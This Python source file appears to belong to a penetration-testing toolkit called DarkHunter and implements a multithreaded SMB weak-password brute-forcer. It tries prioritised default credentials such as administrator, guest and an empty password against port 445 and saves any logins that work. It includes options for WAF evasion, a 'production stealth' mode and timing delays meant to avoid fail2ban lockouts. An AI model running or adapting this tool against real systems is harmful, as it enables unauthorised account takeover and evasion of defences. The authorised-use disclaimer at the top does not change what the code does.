#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
@Project : DarkHunter
@File : smb_brute.py
@Author : 星澄河阮 / @Time : 2026/6/29
@脚本说明 :
============================================================================
SMB 弱口令爆破工具 (走 pysmb 库, NTLMv2)
仅限授权测试使用 — 未经授权对系统进行攻击属违法行为。
============================================================================

【环境要求】
  Python 3.8+
  第三方依赖: pysmb>=1.2 (pip install pysmb, 纯 Python 库, Windows 友好)

【核心特性】
  - 走 pysmb.SMBConnection, NTLMv2 协商
  - WAF opt-in 分片 (跟 mysql/redis_brute 一致)
  - 命中后立即关闭连接, 避免悬挂
  - 4 件套: --output 落盘 / -v 进度 / --quiet 静音 / --no-color 颜色

【典型使用】
  1) 默认:           python smb_brute.py -H 192.168.88.66 -U users.txt -PASS pass.txt
  2) 内网高速:        python smb_brute.py -H 192.168.88.66 -t 30 --no-split-handshake
  3) 生产隐蔽:        python smb_brute.py -H target.com -t 10 --delay 0.2 --waf-mode off
  4) 自动化落盘:      python smb_brute.py -H 88.66 -U users.txt -PASS pass.txt --output hit.txt
"""
from __future__ import annotations

import argparse
import logging
import os
import sys
from pathlib import Path

from tools.dict_loader import load_lines
from tools.net_utils import precheck_port
from tools.brute_runner import run_brute
from tools.result_writer import mask_credential, save_result
from setting.color import env_disables_color
from tools.waf_detect import WafMode, probe_waf, prompt_user_waf_mode

# L3:日志配置走顶层入口 (dispatch + 直接运行都幂等)
from darkhunter.logging_setup import configure_root_logger

configure_root_logger()
logger = logging.getLogger(__name__)

MAX_ERRORS_DEFAULT = 100

# === 字典优先级 (与 mysql/ssh_brute 对齐, 实战高频) ===
PRIORITY_USERS = (
    'administrator',   # Windows 域控默认管理员
    'admin',           # 通用管理员
    'guest',           # 公共账号
    'root',            # 通用 root
    'test',            # 测试账户
    'user',            # 通用用户
    'smbuser',         # 部分 NAS 默认
    'share',           # 共享账号
)
PRIORITY_PASSES = (
    '',                # 空密码 (NAS 常见)
    'password',        # Top 弱口令
    '123456',          # Top 1
    'admin',           # 同 username
    '12345',           # Top 数字
    'smb',             # NAS 厂商默认
    '1234',            # 4 位数字
    'administrator',   # 同 username
    'abc123',          # 字母数字
    'qwerty',          # 键盘序列
    '12345678',        # 8 位数字
    'Password1',       # 复杂度合规默认
)


def _check_pysmb_available() -> None:
    """main() 启动期硬性检查 pysmb; 缺失则 sys.exit(2) + 提示安装."""
    try:
        from pysmb.SMBConnection import SMBConnection  # noqa: F401
    except ImportError:
        logger.error(
            "SMB 协议层需要 pysmb, 当前环境未安装。"
            "请运行: pip install pysmb>=1.2"
        )
        sys.exit(2)


def _validate_runtime_args(args) -> None:
    """startup 参数校验 (与 mysql/ssh/redis_brute 对齐)."""
    if args.threads < 1:
        logger.error(f"--threads 必须 >= 1, 实际 {args.threads}")
        sys.exit(2)
    if args.timeout <= 0:
        logger.error(f"--timeout 必须 > 0, 实际 {args.timeout}")
        sys.exit(2)
    if args.delay < 0:
        logger.error(f"--delay 必须 >= 0, 实际 {args.delay}")
        sys.exit(2)
    if args.max_errors < 1:
        logger.error(f"--max-errors 必须 >= 1, 实际 {args.max_errors}")
        sys.exit(2)


def _validate_output_path(path) -> None:
    """--output 父目录 pre-check (Round 2):防止 save_result 吞 OSError 静默失败."""
    if path is None:
        return
    parent = Path(path).parent
    if str(parent) and not parent.is_dir():
        logger.error(f"--output 父目录不存在: {parent}")
        sys.exit(2)


def _ensure_stderr_handler() -> None:
    """idempotent basicConfig — 直接运行 + dispatch 模式都不挂重复 handler."""
    os.environ.setdefault("PYTHONIOENCODING", "utf-8")
    for stream in (sys.stderr, sys.stdout):
        try:
            if hasattr(stream, "reconfigure"):
                stream.reconfigure(encoding="utf-8", errors="replace")
        except Exception as e:
            logger.debug(f"stream reconfigure utf-8 failed (codepage stays default): {type(e).__name__}: {e}")
    root = logging.getLogger()
    if not any(isinstance(h, logging.StreamHandler) and getattr(h, 'stream', None) is sys.stderr
               for h in root.handlers):
        logging.basicConfig(
            level=logging.INFO,
            format="%(message)s",
            stream=sys.stderr,
        )


def _set_log_level(args) -> None:
    """按 --verbose / --quiet / 默认 三档调 root logger level."""
    if args.quiet:
        logging.disable(logging.CRITICAL)
    elif args.verbose:
        logging.getLogger().setLevel(logging.INFO)
    else:
        logging.getLogger().setLevel(logging.WARNING)


def _resolve_waf_mode(args, host, port, timeout):
    """根据 --waf-mode 和探测结果, 决定是否启用 TCP 分片 (smb 走 mysql 已有分支)."""
    if args.no_split_handshake:
        logger.info("[] --no-split-handshake (alias) 强制禁用 TCP 分片")
        return False
    if args.waf_mode == "off":
        logger.info("[] --waf-mode off 禁用 TCP 分片")
        return False
    if args.waf_mode == "on":
        logger.info("[] --waf-mode on 强制启用 TCP 分片")
        return True
    logger.info("[*] --waf-mode auto, 开始 WAF 探测...")
    try:
        result = probe_waf(host, port, protocol="smb", timeout=timeout)
    except Exception as e:
        logger.warning(f"[!] WAF 探测失败: {type(e).__name__}: {e}, 默认禁用分片")
        return False
    if result.detected is True:
        logger.info(f"[+] WAF 探测命中: {result.reason}, 启用 TCP 分片")
        return True
    if result.detected is False:
        logger.info(f"[] WAF 探测未命中: {result.reason}, 禁用 TCP 分片")
        return False
    logger.warning(f"[!] {result.reason}")
    user_mode = prompt_user_waf_mode(result)
    if user_mode == WafMode.ON:
        return True
    return False


def scan_target(host, port, users, passwords, threads=10, timeout=5, delay=0,
                max_errors=MAX_ERRORS_DEFAULT, quiet=False):
    """多线程爆破单个目标, 返回 [(user, password), ...] (走通用 run_brute).

    SMB 协议是 TCP 长连接, 但 pysmb 库内部不暴露 socket 层 (无 WAF 分片可挂),
    因此 no_split 标志在这里是名义上的, 留给 P1 改造。
    """
    if not precheck_port(host, port, timeout=timeout):
        logger.error(f"[-] {host}:{port} 端口不可达或未开放")
        return []

    ordered_users = list(PRIORITY_USERS) + [u for u in users if u not in PRIORITY_USERS]
    ordered_passes = list(PRIORITY_PASSES) + [p for p in passwords if p not in PRIORITY_PASSES]

    # task tuple: (host, port, user, pwd, timeout, delay) — 6 元 (与 run_brute 对齐)
    tasks = [(host, port, user, pwd, timeout, delay)
             for user in ordered_users
             for pwd in ordered_passes]

    # 协议层透传 6 参 (host, port, user, pwd, timeout, delay)
    def _submit_login(h, p, u, pw, t, d):
        return _try_smb_with_delay(h, p, u, pw, t, d)
    bound_login = _submit_login

    ret = run_brute(
        try_login=bound_login,
        tasks=tasks,
        threads=threads, max_errors=max_errors,
        host_port_label=f"{host}:{port}",
        suppress_print=quiet,
    )
    return [(t[2], t[3]) for t in ret["found"]]


def _try_smb_with_delay(host, port, user, password, timeout, delay):
    """try_smb_login 的薄包装, 显式接 delay (per-worker jitter 在协议层内部)."""
    from brute.tools.smb_utils import try_smb_login
    return try_smb_login(host, port, user, password, timeout=timeout, delay=delay)


def build_parser() -> argparse.ArgumentParser:
    """构建 argparse parser (供 darkhunter dispatcher 复用, --help 自动彩色渲染)."""
    parser = argparse.ArgumentParser(
        prog="smb-brute",
        description="SMB 弱口令爆破工具 (pysmb 库, NTLMv2, opt-in WAF 分片)",
        epilog=(
            "示例 (推荐配置):\n"
            "  1) 默认:           python smb_brute.py -H 192.168.88.66 -U users.txt -PASS pass.txt\n"
            "  2) 内网高速:        python smb_brute.py -H 88.66 -t 30 --no-split-handshake\n"
            "  3) 生产隐蔽:        python smb_brute.py -H target -t 10 --delay 0.2 --waf-mode off\n"
            "  4) 自动化落盘:      python smb_brute.py -H 88.66 -U users.txt -PASS pass.txt --output hit.txt"
        ),
        formatter_class=argparse.RawDescriptionHelpFormatter,
    )
    parser.add_argument("-H", "--host", required=True, help="目标 IP")
    parser.add_argument("-p", "--port", type=int, default=445,
                        help="SMB 端口 (默认 445)")
    parser.add_argument("-U", "--users", default="users.txt", help="用户名字典文件")
    parser.add_argument("-PASS", "--passwords", default="passwd.txt", help="密码字典文件")
    parser.add_argument("-t", "--threads", type=int, default=10,
                        help="并发线程数 (默认 10; 内网推荐 20-30)")
    parser.add_argument("--timeout", type=int, default=5,
                        help="连接超时秒数 (默认 5; SMB 协商+auth 需 3-10s)")
    parser.add_argument("--delay", type=float, default=0,
                        help="每次尝试间隔秒数 (默认 0; 推荐 0.1-0.3 防 fail2ban)")
    parser.add_argument("--max-errors", type=int, default=MAX_ERRORS_DEFAULT,
                        help=f"连续协议错误上限 (默认 {MAX_ERRORS_DEFAULT})")
    parser.add_argument("--no-split-handshake", action="store_true",
                        help="handshake 阶段不分片, 加速 ~30x (WAF Round alias, SMB 长连接名义)")
    parser.add_argument("--waf-mode", choices=["auto", "on", "off"], default="auto",
                        help="WAF 探测模式 (与 mysql/redis_brute 一致): "
                             "auto=探测后决定 (默认), on=强制分片, off=禁用分片")
    parser.add_argument("--output", help="保存发现的弱口令到文件 (POSIX 0600 / Windows icacls)")
    parser.add_argument("-v", "--verbose", action="store_true", help="显示 INFO 进度日志")
    parser.add_argument("--quiet", action="store_true", help="完全静音 (logging.disable CRITICAL)")
    parser.add_argument("--no-color", action="store_true",
                        help="关闭 ANSI 颜色 (也可通过 NO_COLOR=1 环境变量)")
    parser.add_argument("--report", choices=["html", "json", "md"], default=None,
                        help="扫描后自动生成报告 (html/json/md, 默认不生成, 保持向后兼容)")
    return parser


def main() -> int:
    """CLI 入口.

    :return: 退出码 (0 成功/无命中, 1 落盘错, 2 参数错/缺依赖).
    """
    _ensure_stderr_handler()
    parser = build_parser()
    args = parser.parse_args()

    if args.no_color or env_disables_color():
        try:
            from setting.color import set_enabled
            set_enabled(False)
        except Exception as e:
            logger.debug(f"setting.color.set_enabled(False) failed (color stays default): {type(e).__name__}: {e}")

    _set_log_level(args)
    _validate_runtime_args(args)
    _validate_output_path(args.output)

    # pysmb 启动期硬性检查 (graceful 退化提示)
    _check_pysmb_available()

    if not Path(args.users).is_file():
        logger.error(f"用户字典文件不存在: {args.users}")
        sys.exit(2)
    if not Path(args.passwords).is_file():
        logger.error(f"密码字典文件不存在: {args.passwords}")
        sys.exit(2)

    users = load_lines(args.users)
    if not users:
        logger.error("用户字典为空或不存在")
        sys.exit(2)
    passwords = load_lines(args.passwords)
    if not passwords:
        logger.error("密码字典为空或不存在")
        sys.exit(2)

    # WAF 探测 (smb 长连接, opt-in 沿用 mysql/redis 模式)
    _resolve_waf_mode(args, args.host, args.port, args.timeout)

    creds = scan_target(
        args.host, args.port, users, passwords,
        threads=args.threads, timeout=args.timeout,
        delay=args.delay, max_errors=args.max_errors,
        quiet=args.quiet,
    )

    if creds and args.output:
        try:
            for u, p in creds:
                save_result(args.output, f"{args.host}:{args.port} 用户名:{u} 密码:{mask_credential(p)}")
            logger.info(f"结果已保存至 {args.output}")
        except OSError as e:
            logger.error(f"落盘失败: {e}")
            sys.exit(1)

    # === --report opt-in: 落盘后生成报告 (P0-3) ===
    if getattr(args, 'report', None):
        try:
            from tools.report_generator import generate_report
            import time as _time  # Path 走文件顶部 from pathlib import Path (P1-3 v2.2.0 修 UnboundLocalError)
            _end_time = _time.strftime('%Y-%m-%d %H:%M:%S')
            _target = getattr(args, 'host', None) or str(args)
            _metadata = {
                'tool': 'smb-brute',
                'target_range': str(_target),
                'operator': os.environ.get('USERNAME') or os.environ.get('USER') or 'unknown',
                'scan_start_time': getattr(args, '_start_time', _end_time),
                'scan_end_time': _end_time,
            }
            _output_path = Path(args.output).with_suffix(f'.{args.report}')
            generate_report(
                results_dir=Path(args.output).parent,
                output_path=_output_path,
                fmt=args.report,
                metadata=_metadata,
            )
            print(f"[+] 报告已生成: {_output_path}")
        except Exception as e:
            logger.warning(f"[--report] 报告生成失败 (不阻断主流程): {e}")

    return 0


if __name__ == "__main__":
    sys.exit(main())
